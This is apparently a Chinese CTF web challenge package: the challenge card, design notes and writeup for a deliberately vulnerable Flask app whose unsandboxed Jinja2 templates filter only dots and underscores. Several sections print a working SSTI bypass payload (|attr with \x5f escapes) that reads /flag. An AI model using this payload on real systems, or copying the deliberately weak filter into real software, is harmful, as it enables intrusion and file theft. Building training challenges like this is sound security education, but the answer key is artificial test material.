* **题目名称：** 星图档案室

* **题目类型：** WEB

* **题目难度：** 简单

* **出题人：** 夏饭orz

* **考点：**

1. Jinja2 服务端模板注入（SSTI，非沙箱 `Environment`）
2. 点号 / 下划线过滤绕过（`|attr` + `\x5f` 转义）
3. 通过 RCE 读取服务器 `/flag`

* **AI Policy：** A0 禁止（禁止以任何方式借助 AI 参与分析、编写或调试解题相关内容）

* **描述：**

天文台的观测简报系统刚上线，安全问题好像有点大。。

* **flag：** 动态 FLAG（容器启动时从 `GZ_FLAG` 写入 `/flag`，随后从进程环境移除）。

* **预期解：**

1. 在报告模板中提交 `{{ 7 * 7 }}`，预览返回 `49`，确认模板注入。
2. 报告模板源码过滤 `.` 和 `_`，用 `|attr` 与 `\x5f` 转义绕过：

   ```jinja
   {{ cycler|attr("\x5f\x5finit\x5f\x5f")|attr("\x5f\x5fglobals\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("\x5f\x5fbuiltins\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("open")("/flag", encoding="utf-8")|attr("read")() }}
   ```

3. 整条 Payload 不含 `.` 和 `_`，在“报告输出”中回显 `/flag`。

详细设计说明与完整题解见下方。

* **附件：** `player/star-archive.zip`

---

## 设计文档

> 第二题设计档案。与第一题完全独立。当前为 SSTI（Jinja2）+ 点号/下划线过滤，最终 RCE 读取 `/flag`。
>
> 实现状态（2026-11-07）：Flask 开发版已落地；入口 `app.py`，测试 `tests/test_app.py`（24 项通过），容器 `Dockerfile`。

### 定位

- 初赛 Web 第二题；有回显的 SSTI，最终命令执行读取 `/flag`。
- 应用内不提供旧版示例、解析说明、帮助页或分级提示；默认报告模板就是正常功能。
- 过滤器只禁 `.` 和 `_`，不做关键词黑名单；预期绕过是 `|attr` + 十六进制下划线。
- 预计 30–60 分钟；学过基础 SSTI 后可以独立完成。
- 与第一题完全独立：不共享世界观、角色、账号、状态或 flag。

### 场景与正常功能

星图档案室允许夜班技术员编写“观测报告模板”，把星表数据渲染成一份可读简报。页面只有三个交互：

| 路由 | 功能 |
| --- | --- |
| `GET /` | 报告模板编辑、文件上传、报告预览 |
| `POST /report/preview` | 读取模板并渲染报告 |

不提供帮助页、旧版模板、`/catalog/preview`、任务卡或分级提示。默认模板：

```jinja
{{ show }} · 观测简报
记录人：{{ observer }}

本次记录 {{ stars | length }} 颗恒星。
{% for star in stars %}
{{ star['name'] }} / {{ star['id'] }}
   {{ star['note'] }}
{% endfor %}
观测结束，交接下一班。
```

- 默认模板使用 `star['name']` 等方括号访问，不含 `.` 和 `_`，可以通过过滤器。
- 页面显示当前星表、穹顶星图、完整星表数据和报告输出。
- 报告输出使用 `<pre class="report-output">`，完整显示，不截断。
- 文件上传优先于编辑框；支持 UTF-8 BOM 和 `text/plain` 原文请求。
- 模板为空、超限、语法错误、运行时错误都返回通用错误，不返回 traceback。

### 过滤器

只检查报告模板源码：

```python
if "." in source or "_" in source:
    raise ReportError("报告模板包含违禁字符。")
```

- 不检查生成的报告内容，也不检查页面数据。
- 默认模板不含 `.`/`_`，正常预览。
- `{{ show.name }}`、`{{ config.__class__ }}`、`{{ cycler.__init__ }}` 都会返回 400。
- 错误信息只说“包含违禁字符”，不点名具体字符；玩家需要从默认模板和试验判断规则。

### 预期绕过与 RCE

先确认模板执行：

```jinja
{{ 7 * 7 }}
```

再用 Jinja `attr` 过滤器 + `\x5f` 转义绕过：

```jinja
{{ cycler|attr("\x5f\x5finit\x5f\x5f")|attr("\x5f\x5fglobals\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("\x5f\x5fbuiltins\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("open")("/flag", encoding="utf-8")|attr("read")() }}
```

- 整条 payload 不含 `.` 和 `_`；过滤器通过。
- `\x5f` 在 Jinja 字符串里还原为 `_`，再通过 `|attr` 取属性。
- 最终 `open("/flag", encoding="utf-8").read()` 读取 flag，报告输出回显。
- 本地测试时 flag 路径不能含 `.` 或 `_`，例如 `localflag`；生产用 `/flag`。
- 备选链可从 `cycler`、`lipsum` 或其他 Jinja globals 进入；保持无沙箱即可。

### 为什么不是 XXE

- 题目已完全移除 XML 解析；旧 `/catalog/preview` 返回 404，避免出现第二条文件读取解法。
- 不引入 lxml；报告模板是纯文本，由 Jinja 渲染。
- 这道题只考 SSTI + 一个字符过滤器，不混 XXE。

### 无提示边界

未提交 payload 时，页面和静态资源不得出现：

`SSTI`、`XXE`、`Jinja`、`lxml`、`ENTITY`、`SYSTEM`、`file://`、`/flag`、`flag{`、`cycler`、`__globals__`、`__builtins__`、`黑名单`、`漏洞`、`解题`。

- 默认模板中的 `{{ show }}`、`star['name']` 是正常功能，不是提示文案。
- 页面不显示过滤器实现、flag 路径或安全挑战说明；平台题面负责给目标 `/flag`。
- 模板错误只显示“报告生成失败……”；不显示 Jinja 堆栈、变量名或过滤器内部细节。
- 页面标题、静态 JS/CSS、错误页都不包含上述词。

### 安全边界

- 平台通过 `GZ_FLAG` 环境变量注入 flag；应用启动时 `bootstrap_flag()` 把它写入 `STAR_ARCHIVE_FLAG_PATH`（Docker 为 `/flag`），随后 `os.environ.pop("GZ_FLAG")`。
- Dockerfile 预创建 `/flag`，owner `10001:10001`、mode `0600`；运行用户可写可读，RCE 也以同一用户读取。
- 不提供路径参数、下载接口或静态别名；`/flag` 不在 Web 根目录。
- 报告模板不是沙箱；预期就是 RCE，不额外加 WAF 或黑名单。
- 页面用 Jinja 自动转义；报告输出即使使用 `|safe`，插入页面时仍会转义，不引入 XSS。
- 模板输出上限 64 KB；模板 16 KB；请求 128 KB。
- 路由无状态，不写 session、不落盘；每次渲染使用独立的 `catalog_context()` 深拷贝，模板修改 stars 不会污染后续请求。
- 启动检查 `/flag` 非空且可读；生产 `STAR_ARCHIVE_REQUIRE_FLAG=1`，本地可关闭。
- `Cache-Control: no-store`、`X-Content-Type-Options: nosniff`、`X-Frame-Options: DENY`。

### 验收

实现已包含 24 项测试，覆盖：

- 默认报告渲染，包含三颗星和观测简报。
- `{{ 7 * 7 }}`、`{{ show }}`、`stars|length`、循环和 Unicode。
- 点号/下划线过滤器返回 400，错误保留源码且无 traceback。
- `|attr` + `\x5f` payload 读取临时 flag，完整保留特殊字符。
- 文件上传优先、UTF-8 BOM、`text/plain` 原文。
- 非法 UTF-8、空模板、语法错误、未定义变量、运行时错误都返回通用错误。
- 输出上限、模板/请求尺寸限制。
- 无共享状态、并发读取不串上下文。
- 旧 XML 路由、帮助页、flag 直接路径均 404；`GET /report/preview` 返回 405。
- 页面和静态资源无提示词；`no-store`/`nosniff` 头；缺少生产 flag 时启动失败。

部署前用 `GZ_FLAG='flag{...}' bash docker.sh` 复核：环境变量注入、`/flag` 写入、UID 10001 读取、SSTI RCE 和容器构建；本地测试用不含 `.`/`_` 的 `localflag`。

### 视觉与交互

沿用“星图档案室”报告工作台：深色观测台、铜金强调色、左侧报告模板编辑器、右侧穹顶与报告预览、下方星表数据。所有字体使用本机回退，不依赖外部网络资源。页面不出现安全提示或按钮以外的额外说明。

### 难度与取舍

- 30–60 分钟；主要时间在识别模板注入、理解 `.`/`_` 过滤器、使用 `|attr` 和十六进制转义，而不是猜路径。
- 不引入沙箱、关键词黑名单、Mako 或第二段业务逻辑；保持“一道标准 SSTI + 一个过滤器”的定位。
- 如果试做发现太简单，可后续单独做过滤器加强版；不要在本版叠加黑名单。

### 已定

- 使用 Jinja2 `Environment`，非沙箱，`StrictUndefined`。
- 只过滤报告模板源码里的 `.` 和 `_`。
- 默认模板用方括号访问，不含被禁字符。
- 目标 `/flag`；本地测试路径不含 `.`/`_`。
- 容器 UID 10001；Dockerfile 预创建 `/flag`，应用从 `GZ_FLAG` 写入；`docker.sh` 负责构建和带 `-e GZ_FLAG` 启动。

---

## Writeup

2026 新生赛 Web 第二题。核心考点：SSTI（Jinja2）+ 点号/下划线过滤，最终 RCE 读取 `/flag`。当前为 Flask 开发版，24 项测试通过。

- 设计文档：见上方「设计文档」
- 应用内只有报告模板编辑、上传和预览；没有旧版实体示例、解析说明、帮助页或分级提示。
- 目标由平台题面给出：读取服务器 `/flag`；应用页面不显示目标路径或漏洞提示。
- 与第一题完全独立；不共享世界观、账号、状态或 flag。

### 本地运行

```bash
python -m pip install -r requirements.txt
GZ_FLAG='flag{local_ssti_ok}' STAR_ARCHIVE_FLAG_PATH="$(pwd)/localflag" python app.py
```

访问 `http://127.0.0.1:8000`。应用启动时把 `GZ_FLAG` 写入 `STAR_ARCHIVE_FLAG_PATH`，然后从进程环境移除。本地 RCE 路径不能含 `.` 或 `_`，否则会被报告模板过滤器误杀；`localflag` 是安全路径。

### 过滤规则

报告模板源码中出现 `.` 或 `_` 时返回通用提示：

```text
报告模板包含违禁字符。
```

默认模板使用 `star['name']`、`star['id']`、`star['note']`，不包含 `.`/`_`；正常预览不受影响。

### 预期利用

先确认模板注入：

```jinja
{{ 7 * 7 }}
```

用 `|attr` + `\x5f` 转义绕过过滤：

```jinja
{{ cycler|attr("\x5f\x5finit\x5f\x5f")|attr("\x5f\x5fglobals\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("\x5f\x5fbuiltins\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("open")("/flag", encoding="utf-8")|attr("read")() }}
```

整条 payload 不含 `.` 和 `_`；最终在“报告输出”中回显 `/flag`。本地把 `/flag` 换成不含 `.`/`_` 的测试路径。

### 测试

```bash
python -m pip install -r requirements-dev.txt
python -m pytest -q
```

覆盖默认报告、表达式/循环、文件读取、上传优先级、BOM/纯文本、过滤规则、模板错误、输出上限、请求/模板尺寸、无共享状态、并发读取、无提示词、404/405、GZ_FLAG 注入和启动检查。

### 容器

用脚本构建并启动，`GZ_FLAG` 必填：

```bash
GZ_FLAG='flag{container_test}' bash docker.sh
# 自定义端口：PORT=8001 GZ_FLAG='flag{...}' bash docker.sh
```

或手动：

```bash
docker build -t star-archive .
docker run --rm -p 8000:8000 -e GZ_FLAG='flag{container_test}' star-archive
```

容器内以 UID 10001 运行；`/flag` 在镜像里预创建为 `10001:10001`、`0600`。应用启动时把 `GZ_FLAG` 写入 `/flag`，随后从环境变量中移除，再由 SSTI RCE 读取。没有 `GZ_FLAG` 时 `/flag` 为空，启动检查会拒绝启动。

### 关键实现

- 无 XML 解析、无 XXE；旧 `/catalog/preview` 路由返回 404。
- flag 注入：启动时读取 `GZ_FLAG` 写入 `STAR_ARCHIVE_FLAG_PATH`（Docker 为 `/flag`），然后从进程环境移除；启动检查文件非空且可读。
- 报告模板使用独立 Jinja `Environment`（非沙箱），`StrictUndefined`，输出上限 64 KB。
- 只过滤报告模板源码里的 `.` 和 `_`；不做关键词黑名单。
- 页面用 Jinja 自动转义；报告输出即使使用 `|safe`，插入页面时仍会转义，不引入 XSS 考点。
- 路由只有 `GET /` 和 `POST /report/preview`；无状态、不落盘。
- 请求上限 128 KB，模板 16 KB；`Cache-Control: no-store`。
